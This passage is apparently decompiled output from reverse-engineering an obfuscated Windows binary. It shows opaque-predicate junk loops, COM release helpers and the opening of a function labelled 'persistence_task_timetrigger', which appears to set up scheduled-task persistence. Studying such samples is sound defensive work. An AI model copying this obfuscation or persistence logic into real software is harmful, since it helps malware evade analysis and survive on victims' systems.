                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                              }
                                            }
                                          }
                                        }
                                      }
                                      goto LAB_14006a70d;
                                    }
                                  }
                                  if (((uVar8 ^ (uint)&local_759 ^ 0xe6ef57f7) * 0x53716780 >> 0x1e
                                      & 1) != 0) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  }
                                  if ((((uVar8 ^ (uint)&local_759) + 0xc3bc4a90 ^ 0xae731b0f) *
                                       0x7a8cf800 >> 0x1b & 1) != 0) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  }
                                  goto LAB_14006a70d;
                                }
                              }
                              local_2f4 = (((uVar8 ^ (uint)&local_759) + 0x603eec41 ^ 0xbe04633a) *
                                           -0x2b842800 >> 0x17 & 1) == 0;
                              if (!(bool)local_2f4) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_2f0 = 0;
                              }
                              goto LAB_14006a70d;
                            }
                          }
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x30d828fa;
                          local_334 = ((uVar9 * -0x1ac52b80 ^ uVar9 * 0x2bca75a9 >> 0xd) >> 0x10 & 1
                                      ) == 0;
                          if (!(bool)local_334) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_330 = 0;
                          }
                          local_32c = ((uVar8 ^ (uint)&local_759 ^ 0x60497473) * 0x6ef56f80 >> 0x1b
                                      & 1) == 0;
                          if (!(bool)local_32c) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_328 = 0;
                          }
                          goto LAB_14006a70d;
                        }
                      }
                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0x2993c981;
                      uVar12 = uVar9 + 0x4430ac9c;
                      local_514 = (uVar12 + (uVar9 ^ uVar12) * 0x4430ac9d >> 0x1c & 1) == 0;
                      if (!(bool)local_514) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_510 = 0;
                      }
                      goto LAB_14006a70d;
                    }
                  }
                  uVar9 = uVar8 ^ (uint)&local_759 ^ 0x73ab114a;
                  uVar12 = uVar9 + 0x805ef6cf;
                  local_56c = (uVar12 + (uVar9 ^ uVar12) * -0x7fa10931 >> 3 & 1) == 0;
                  if (!(bool)local_56c) {
                    uVar9 = 0;
                    do {
                      uVar9 = uVar9 + 1;
                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                    local_568 = 0;
                  }
                }
              }
            }
          }
LAB_14006a70d:
          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x17a7bcb9;
          uVar12 = uVar9 + 0x86e4816b;
          if ((uVar12 + (uVar9 ^ uVar12) * -0x791b7e95 >> 3 & 1) != 0) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
          }
          if ((((uVar8 ^ (uint)&local_759) + 0x2bbcf8dc ^ 0xf8e468a6) * -0x3b7c2800 >> 0xd & 1) != 0
             ) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
          }
          FUN_14006b150(&local_198);
          if ((((uVar8 ^ (uint)&local_759) + 0xb99b493d ^ 0xd7d29335) * 0x4ed04800 >> 0x14 & 1) != 0
             ) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
          }
          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x8e2f1644;
          uVar12 = uVar9 + 0x44022e0b;
          if ((uVar12 + (uVar9 ^ uVar12) * 0x44022e0b >> 0x1c & 1) != 0) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
          }
          FUN_14006b0d0((longlong *)&local_1f0);
          FUN_14006b110((longlong *)&local_1e8);
          if ((((uVar8 ^ (uint)&local_759) + 0xf42ad58 ^ 0x47ffd417) * 0x48bd794f >> 0x17 & 1) != 0)
          {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
          }
          FUN_14006b090((longlong *)&local_1e0);
          FUN_14006b010((longlong *)&local_200);
          FUN_14006b050((longlong *)&local_1d8);
          FUN_14006af80((longlong *)&local_1d0);
          FUN_14006af00((longlong *)&local_248);
          if ((((uVar8 ^ (uint)&local_759) + 0xab2fc250 ^ 0x37507377) * -0x276c800 >> 0x1d & 1) != 0
             ) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
          }
          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xdc942009;
          uVar12 = uVar9 + 0x92d98af4;
          if ((uVar12 + (uVar9 ^ uVar12) * -0x6d26750b >> 0x11 & 1) != 0) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
          }
          FUN_14006aec0((longlong *)&local_1c8);
          FUN_14006af40((longlong *)&local_1c0);
          if ((((uVar8 ^ (uint)&local_759) + 0x7f336ff6 ^ 0xc413405b) * 0x17d6800 >> 0x1e & 1) != 0)
          {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
          }
          FUN_14006b190((longlong *)&local_240);
          FUN_14006ae30((longlong *)&local_210);
          FUN_14006b1d0((longlong *)&local_230);
          if (DAT_1400c3840 != (code *)0x0) {
            if ((((uVar8 ^ (uint)&local_759) + 0xc1ca4ab2 ^ 0x34f6ab37) * -0x18f3d800 >> 0x11 & 1)
                != 0) {
              uVar9 = 0;
              do {
                uVar9 = uVar9 + 1;
              } while (uVar9 < ((uint)&local_759 & 3) + 1);
            }
            (*DAT_1400c3840)();
          }
          if ((((uVar8 ^ (uint)&local_759) + 0x890309d5 ^ 0x1b983428) * -0x26101800 >> 0x19 & 1) !=
              0) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
          }
          if ((((uVar8 ^ (uint)&local_759) + 0x1e67a97f ^ 0x1db0a10e) * -0x47bc7800 >> 0x1a & 1) !=
              0) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
          }
          local_1b0 = local_754;
          goto LAB_14006ac70;
        }
      }
    }
  }
  local_1b0 = -0x7ff8ffa9;
LAB_14006ac70:
  uVar8 = uVar8 ^ (uint)&local_759 ^ 0x2a98c7b5;
  if (((uVar8 * 0x3ef59c80 ^ uVar8 * -0x478214c7 >> 0xd) >> 0x10 & 1) != 0) {
    uVar8 = 0;
    do {
      uVar8 = uVar8 + 1;
    } while (uVar8 < ((uint)&local_759 & 3) + 1);
  }
  return local_1b0;
}

/* ---- FUN_14006acf0 @ 0x14006acf0 ---- */
undefined4 FUN_14006acf0(void)

{
  int iVar1;
  undefined4 local_18;
  undefined4 local_14;
  undefined8 local_10;
  undefined4 local_6;
  undefined2 local_2;
  
  if (((DAT_1400ab2b8 == (code *)0x0) || (DAT_1400ab2c0 == (code *)0x0)) ||
     (DAT_1400ab2c8 == (code *)0x0)) {
    local_14 = 0;
  }
  else {
    local_18 = 0;
    local_6 = DAT_1400a7adc;
    local_2 = DAT_1400a7ae0;
    local_10 = 0;
    iVar1 = (*DAT_1400ab2b8)(&local_6,2,0x20,0x220,0,0,0,0,0,0,&local_10);
    if (iVar1 != 0) {
      (*DAT_1400ab2c0)(0,local_10,&local_18);
      (*DAT_1400ab2c8)(local_10);
    }
    local_14 = local_18;
  }
  return local_14;
}

/* ---- FUN_14006ade0 @ 0x14006ade0 ---- */
undefined8 FUN_14006ade0(undefined *param_1,LPCWSTR param_2)

{
  int iVar1;
  undefined8 local_18;
  
  if (param_2 == (LPCWSTR)0x0) {
    local_18 = 0;
  }
  else {
    iVar1 = lstrlenW(param_2);
    local_18 = (*(code *)param_1)(param_2,iVar1);
  }
  return local_18;
}

/* ---- FUN_14006ae30 @ 0x14006ae30 ---- */
void FUN_14006ae30(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- str_14006ae70 @ 0x14006ae70 ---- */
longlong str_14006ae70(void)

{
  FUN_1400a5c20(0x1400a7ae2,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xc10);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xc10;
}

/* ---- FUN_14006aec0 @ 0x14006aec0 ---- */
void FUN_14006aec0(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_14006af00 @ 0x14006af00 ---- */
void FUN_14006af00(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_14006af40 @ 0x14006af40 ---- */
void FUN_14006af40(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_14006af80 @ 0x14006af80 ---- */
void FUN_14006af80(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- str_14006afc0 @ 0x14006afc0 ---- */
longlong str_14006afc0(void)

{
  FUN_1400a5800(0x1400a7b20,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xc50);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xc50;
}

/* ---- FUN_14006b010 @ 0x14006b010 ---- */
void FUN_14006b010(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_14006b050 @ 0x14006b050 ---- */
void FUN_14006b050(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_14006b090 @ 0x14006b090 ---- */
void FUN_14006b090(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_14006b0d0 @ 0x14006b0d0 ---- */
void FUN_14006b0d0(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_14006b110 @ 0x14006b110 ---- */
void FUN_14006b110(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_14006b150 @ 0x14006b150 ---- */
void FUN_14006b150(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_14006b190 @ 0x14006b190 ---- */
void FUN_14006b190(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- FUN_14006b1d0 @ 0x14006b1d0 ---- */
void FUN_14006b1d0(longlong *param_1)

{
  if (*param_1 != 0) {
    (**(code **)(*(longlong *)*param_1 + 0x10))();
    *param_1 = 0;
  }
  return;
}

/* ---- persistence_task_timetrigger @ 0x14006b210 ---- */
int persistence_task_timetrigger(LPCWSTR param_1,LPCWSTR param_2,LPCWSTR param_3,uint param_4)

{
  ushort uVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  ushort uVar14;
  ushort uVar15;
  short sVar16;
  ushort uVar17;
  ushort uVar18;
  bool bVar19;
  uint uVar20;
  int iVar21;
  LPCWSTR pWVar22;
  uint uVar23;
  uint uVar24;
  undefined1 local_7b9;
  undefined4 local_7b8;
  int local_7b4;
  int local_7b0;
  int local_7ac;
  int local_7a8;
  undefined1 local_7a4;
  undefined1 local_7a0;
  undefined1 local_79c;
  undefined1 local_798;
  undefined1 local_794;
  undefined1 local_790;
  undefined1 local_78c;
  undefined1 local_788;
  undefined1 local_784;
  undefined1 local_780;
  undefined1 local_77c;
  undefined1 local_778;
  undefined1 local_774;
  undefined1 local_770;
  undefined1 local_76c;
  undefined1 local_768;
  undefined1 local_764;
  undefined1 local_760;
  undefined1 local_75c;
  undefined1 local_758;
  undefined1 local_754;
  undefined1 local_750;
  undefined1 local_74c;
  undefined1 local_748;
  undefined1 local_744;
  undefined1 local_740;
  undefined1 local_73c;
  undefined1 local_738;
  undefined1 local_734;
  undefined1 local_730;
  undefined1 local_72c;
  undefined1 local_728;
  undefined1 local_724;
  undefined1 local_720;
  undefined1 local_71c;
  undefined1 local_718;
  undefined1 local_714;
  undefined1 local_710;
  undefined1 local_70c;
  undefined1 local_708;
  undefined1 local_704;
  undefined1 local_700;
  undefined1 local_6fc;
  undefined1 local_6f8;
  undefined1 local_6f4;
  undefined1 local_6f0;
  undefined1 local_6ec;
  undefined1 local_6e8;
  undefined1 local_6e4;
  undefined1 local_6e0;
  undefined1 local_6dc;
  undefined1 local_6d8;
  undefined1 local_6d4;
  undefined1 local_6d0;
  undefined1 local_6cc;
  undefined1 local_6c8;
  undefined1 local_6c4;
  undefined1 local_6c0;
  undefined1 local_6bc;
  undefined1 local_6b8;
  undefined1 local_6b4;
  undefined1 local_6b0;
  undefined1 local_6ac;
  undefined1 local_6a8;
  undefined1 local_6a4;
  undefined1 local_6a0;
  undefined1 local_69c;
  undefined1 local_698;
  undefined1 local_694;
  undefined1 local_690;
  undefined1 local_68c;
  undefined1 local_688;
  undefined1 local_684;
  undefined1 local_680;
  undefined1 local_67c;
  undefined1 local_678;
  undefined1 local_674;
  undefined1 local_670;
  undefined1 local_66c;
  undefined1 local_668;
  undefined1 local_664;
  undefined1 local_660;
  undefined1 local_65c;
  undefined1 local_658;
  undefined1 local_654;
  undefined1 local_650;
  undefined1 local_64c;
  undefined1 local_648;
  undefined1 local_644;
  undefined1 local_640;
  undefined1 local_63c;
  undefined1 local_638;
  undefined1 local_634;
  undefined1 local_630;
  undefined1 local_62c;
  undefined1 local_628;
  undefined1 local_624;
  undefined1 local_620;
  undefined1 local_61c;
  undefined1 local_618;
  undefined1 local_614;
  undefined1 local_610;
  undefined1 local_60c;
  undefined1 local_608;
  undefined1 local_604;
  undefined1 local_600;
  undefined1 local_5fc;
  undefined1 local_5f8;
  undefined1 local_5f4;
  undefined1 local_5f0;
  undefined1 local_5ec;
  undefined1 local_5e8;
  undefined1 local_5e4;
  undefined1 local_5e0;
  undefined1 local_5dc;
  undefined1 local_5d8;
  undefined1 local_5d4;
  undefined1 local_5d0;
  undefined1 local_5cc;
  undefined1 local_5c8;
  undefined1 local_5c4;
  undefined1 local_5c0;
  undefined1 local_5bc;
  undefined1 local_5b8;
  undefined1 local_5b4;
  undefined1 local_5b0;
  undefined1 local_5ac;
  undefined1 local_5a8;
  undefined1 local_5a4;
  undefined1 local_5a0;
  undefined1 local_59c;
  undefined1 local_598;
  undefined1 local_594;
  undefined1 local_590;
  undefined1 local_58c;
  undefined1 local_588;
  undefined1 local_584;
  undefined1 local_580;
  undefined1 local_57c;
  undefined1 local_578;
  undefined1 local_574;
  undefined1 local_570;
  undefined1 local_56c;
  undefined1 local_568;
  undefined1 local_564;
  undefined1 local_560;
  undefined1 local_55c;
  undefined1 local_558;
  undefined1 local_554;
  undefined1 local_550;
  undefined1 local_54c;
  undefined1 local_548;
  undefined1 local_544;
  undefined1 local_540;
  undefined1 local_53c;
  undefined1 local_538;
  undefined1 local_534;
  undefined1 local_530;
  undefined1 local_52c;
  undefined1 local_528;
  undefined1 local_524;
  undefined1 local_520;
  undefined1 local_51c;
  undefined1 local_518;
  undefined1 local_514;
  undefined1 local_510;
  undefined1 local_50c;
  undefined1 local_508;
  undefined1 local_504;
  undefined1 local_500;
  undefined1 local_4fc;
  undefined1 local_4f8;
  undefined1 local_4f4;
  undefined1 local_4f0;
  undefined1 local_4ec;
  undefined1 local_4e8;
  undefined1 local_4e4;
  undefined1 local_4e0;
  undefined1 local_4dc;
  undefined1 local_4d8;
  undefined1 local_4d4;
  undefined1 local_4d0;
  undefined1 local_4cc;
  undefined1 local_4c8;
  undefined1 local_4c4;
  undefined1 local_4c0;
  undefined1 local_4bc;
  undefined1 local_4b8;
  undefined1 local_4b4;
  undefined1 local_4b0;
  undefined1 local_4ac;
  undefined1 local_4a8;
  undefined1 local_4a4;
  undefined1 local_4a0;
  undefined1 local_49c;
  undefined1 local_498;
  undefined1 local_494;
  undefined1 local_490;
  undefined1 local_48c;
  undefined1 local_488;
  undefined1 local_484;
  undefined1 local_480;
  undefined1 local_47c;
  undefined1 local_478;
  undefined1 local_474;
  undefined1 local_470;
  undefined1 local_46c;
  undefined1 local_468;
  undefined1 local_464;
  undefined1 local_460;
  undefined1 local_45c;
  undefined1 local_458;
  undefined1 local_454;
  undefined1 local_450;
  undefined1 local_44c;
  undefined1 local_448;
  undefined1 local_444;
  undefined1 local_440;
  undefined1 local_43c;
  undefined1 local_438;
  undefined1 local_434;
  undefined1 local_430;
  undefined1 local_42c;
  undefined1 local_428;
  undefined1 local_424;
  undefined1 local_420;
  undefined1 local_41c;
  undefined1 local_418;
  undefined1 local_414;
  undefined1 local_410;
  undefined1 local_40c;
  undefined1 local_408;
  undefined1 local_404;
  undefined1 local_400;
  undefined1 local_3fc;
  undefined1 local_3f8;
  undefined1 local_3f4;
  undefined1 local_3f0;
  undefined1 local_3ec;
  undefined1 local_3e8;
  undefined1 local_3e4;
  undefined1 local_3e0;
  undefined1 local_3dc;
  undefined1 local_3d8;
  undefined1 local_3d4;
  undefined1 local_3d0;
  undefined1 local_3cc;
  undefined1 local_3c8;
  undefined1 local_3c4;
  undefined1 local_3c0;
  undefined1 local_3bc;
  undefined1 local_3b8;
  undefined1 local_3b4;
  undefined1 local_3b0;
  undefined1 local_3ac;
  undefined1 local_3a8;
  undefined1 local_3a4;
  undefined1 local_3a0;
  undefined1 local_39c;
  undefined1 local_398;
  undefined1 local_394;
  undefined1 local_390;
  undefined1 local_38c;
  undefined1 local_388;
  undefined1 local_384;
  undefined1 local_380;
  undefined1 local_37c;
  undefined1 local_378;
  undefined1 local_374;
  undefined1 local_370;
  undefined1 local_36c;
  undefined1 local_368;
  undefined1 local_364;
  undefined1 local_360;
  undefined1 local_35c;
  undefined1 local_358;
  undefined1 local_354;
  undefined1 local_350;
  undefined1 local_34c;
  undefined1 local_348;
  undefined1 local_344;
  undefined1 local_340;
  undefined1 local_33c;
  undefined1 local_338;
  undefined1 local_334;
  undefined1 local_330;
  undefined1 local_32c;
  undefined1 local_328;
  undefined1 local_324;
  undefined1 local_320;
  undefined1 local_31c;
  undefined1 local_318;
  undefined1 local_314;
  undefined1 local_310;
  undefined1 local_30c;
  undefined1 local_308;
  undefined1 local_304;
  undefined1 local_300;
  undefined1 local_2fc;
  undefined1 local_2f8;
  undefined1 local_2f4;
  undefined1 local_2f0;
  undefined1 local_2ec;
  undefined1 local_2e8;
  undefined1 local_2e4;
  undefined1 local_2e0;
  undefined1 local_2dc;
  undefined1 local_2d8;
  undefined1 local_2d4;
  undefined1 local_2d0;
  undefined1 local_2cc;
  undefined1 local_2c8;
  undefined1 local_2c4;
  undefined1 local_2c0;
  undefined1 local_2bc;
  undefined1 local_2b8;
  undefined1 local_2b4;
  undefined1 local_2b0;
  undefined1 local_2ac;
  longlong *local_2a8;
  longlong *local_2a0;
  uint local_294;
  longlong *local_290;
  undefined8 local_288;
  undefined8 local_280;
  undefined8 local_278;
  longlong *local_270;
  longlong *local_268;
  short local_25c;
  longlong *local_258;
  longlong local_250;
  longlong *local_248;
  undefined8 *local_240;
  longlong *local_238;
  undefined8 *local_230;
  longlong *local_228;
  longlong *local_220;
  longlong *local_218;
  uint local_20c;
  uint local_204;
  longlong local_200;
  longlong *local_1f8;
  longlong local_1f0;
  longlong local_1e8;
  longlong local_1e0;
  longlong local_1d8;
  longlong local_1d0;
  longlong local_1c8;
  longlong local_1c0;
  longlong local_1b8;
  LPCWSTR local_1b0;
  LPCWSTR local_1a8;
  LPCWSTR local_1a0;
  int local_194;
  longlong local_190;
  short local_188 [16];
  undefined8 local_168;
  undefined8 local_160;
  undefined8 local_158;
  undefined8 local_150;
  undefined8 local_148;
  undefined8 local_140;
  undefined8 local_138;
  undefined8 local_130;
  undefined8 local_128;
  undefined8 local_120;
  undefined8 local_118;
  undefined8 local_110;
  undefined8 local_108;
  undefined8 local_100;
  undefined8 local_f8;
  undefined8 local_f0;
  undefined8 local_e8;
  undefined8 local_e0;
  undefined8 local_d8;
  undefined8 local_d0;
  undefined8 local_c8;
  undefined8 local_c0;
  undefined8 local_b8;
  undefined8 local_b0;
  _SYSTEMTIME local_a8;
  WCHAR local_98 [32];
  WCHAR local_58 [36];
  
  local_204 = (uint)&local_7b9 ^ 0x7d9ab19;
  uVar20 = (uint)&local_7b9 ^ 0x1ef6a138;
  local_7b8 = 0x1cc2c307;
  local_7b0 = -0x609fd771;
  if (param_1 == (LPCWSTR)0x0) {
    return -0x7ff8ffa9;
  }
  local_7a4 = (((uVar20 ^ (uint)&local_7b9) + 0xab585cbc ^ 0xc564b987) * -0x18d62800 >> 0xe & 1) ==
              0;
  if (!(bool)local_7a4) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_7a0 = 0;
  }
  local_79c = (((uVar20 ^ (uint)&local_7b9) + 0x518e99dc ^ 0xad16f502) * -0x3679321 >> 0x17 & 1) ==
              0;
  if (!(bool)local_79c) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_798 = 0;
  }
  local_794 = (((uVar20 ^ (uint)&local_7b9) + 0x9df3d310 ^ 0xcfdb734e) * 0x5228a05f >> 0x1e & 1) ==
              0;
  if (!(bool)local_794) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_790 = 0;
  }
  if (*param_1 == L'\0') {
    return -0x7ff8ffa9;
  }
  local_78c = (((uVar20 ^ (uint)&local_7b9) + 0x8305167e ^ 0xc37532a0) * -0x7ed90800 >> 0x1e & 1) ==
              0;
  if (!(bool)local_78c) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_788 = 0;
  }
  if (param_2 == (LPCWSTR)0x0) {
    return -0x7ff8ffa9;
  }
  local_784 = (((uVar20 ^ (uint)&local_7b9) + 0xd0d7cdb2 ^ 0x4924501e) * -0x660c6253 >> 0x18 & 1) ==
              0;
  if (!(bool)local_784) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_780 = 0;
  }
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xfde6d6cc;
  local_77c = ((uVar23 * 0x3685f980 ^ uVar23 * 0x4e6d0bf3 >> 0xd) >> 8 & 1) == 0;
  if (!(bool)local_77c) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_778 = 0;
  }
  if (*param_2 == L'\0') {
    return -0x7ff8ffa9;
  }
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x6d0068fa;
  uVar24 = uVar23 + 0xe4934dc2;
  local_774 = (uVar24 + (uVar23 ^ uVar24) * -0x1b6cb23d >> 4 & 1) == 0;
  if (!(bool)local_774) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_770 = 0;
  }
  if ((int)param_4 < 1) {
    return -0x7ff8ffa9;
  }
  local_76c = (((uVar20 ^ (uint)&local_7b9) + 0x9330bbc8 ^ 0x7bceff21) * -0xdd8b800 >> 0x19 & 1) ==
              0;
  if (!(bool)local_76c) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_768 = 0;
  }
  local_7b4 = 0x80004005;
  local_20c = param_4;
  local_1b0 = param_1;
  local_1a8 = param_2;
  local_1a0 = param_3;
  FUN_1400a4370((undefined2 *)&local_288);
  local_290 = (longlong *)0x0;
  local_764 = ((uVar20 ^ (uint)&local_7b9 ^ 0x827506f3) * -0x30727580 >> 0x18 & 1) == 0;
  if (!(bool)local_764) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_760 = 0;
  }
  local_268 = (longlong *)0x0;
  local_75c = (((uVar20 ^ (uint)&local_7b9) + 0xbd90b85a ^ 0x6e0d783e) * -0x11fcd800 >> 0x17 & 1) ==
              0;
  if (!(bool)local_75c) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_758 = 0;
  }
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xbfd91615;
  uVar24 = uVar23 + 0x7d0b8b70;
  local_754 = (uVar24 + (uVar23 ^ uVar24) * 0x7d0b8b71 & 1) == 0;
  if (!(bool)local_754) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_750 = 0;
  }
  local_2a0 = (longlong *)0x0;
  local_74c = ((uVar20 ^ (uint)&local_7b9 ^ 0x4e5468f8) * -0x2a179e25 >> 0xe & 1) == 0;
  if (!(bool)local_74c) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_748 = 0;
  }
  local_744 = (((uVar20 ^ (uint)&local_7b9) + 0x9feb7edf ^ 0x84544f1f) * 0x1bbf31c1 >> 0x1a & 1) ==
              0;
  if (!(bool)local_744) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_740 = 0;
  }
  local_218 = (longlong *)0x0;
  local_220 = (longlong *)0x0;
  local_2a8 = (longlong *)0x0;
  local_228 = (longlong *)0x0;
  local_73c = (((uVar20 ^ (uint)&local_7b9) + 0x7ab24123 ^ 0x57a5b50a) * 0x2d17f429 >> 0x16 & 1) ==
              0;
  if (!(bool)local_73c) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_738 = 0;
  }
  local_230 = (undefined8 *)0x0;
  local_270 = (longlong *)0x0;
  local_238 = (longlong *)0x0;
  local_240 = (undefined8 *)0x0;
  local_248 = (longlong *)0x0;
  local_1f0 = 0;
  local_194 = FUN_14006acf0();
  local_734 = (((uVar20 ^ (uint)&local_7b9) + 0x6fdcf750 ^ 0xe5a9261d) * -0x51759800 >> 0xf & 1) ==
              0;
  if (!(bool)local_734) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_730 = 0;
  }
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x58d8a8ed;
  uVar24 = uVar23 + 0x710d33d2;
  local_72c = (uVar24 + (uVar23 ^ uVar24) * 0x710d33d3 >> 10 & 1) == 0;
  if (!(bool)local_72c) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_728 = 0;
  }
  local_724 = -1 < (int)(((uVar20 ^ (uint)&local_7b9) + 0x5a1c98f0 ^ 0x7153fc76) * 0x2b4f6487);
  if (!(bool)local_724) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_720 = 0;
  }
  local_7b4 = (*DAT_1400c3830)(0,0);
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xfc58b9f0;
  uVar24 = uVar23 + 0x109e8a40;
  local_71c = (uVar24 + (uVar23 ^ uVar24) * 0x109e8a41 >> 5 & 1) == 0;
  if (!(bool)local_71c) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_718 = 0;
  }
  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x3b011d7a;
  uVar24 = uVar23 + 0x651d8557;
  local_714 = (uVar24 + (uVar23 ^ uVar24) * 0x651d8557 >> 7 & 1) == 0;
  if (!(bool)local_714) {
    uVar23 = 0;
    do {
      uVar23 = uVar23 + 1;
    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
    local_710 = 0;
  }
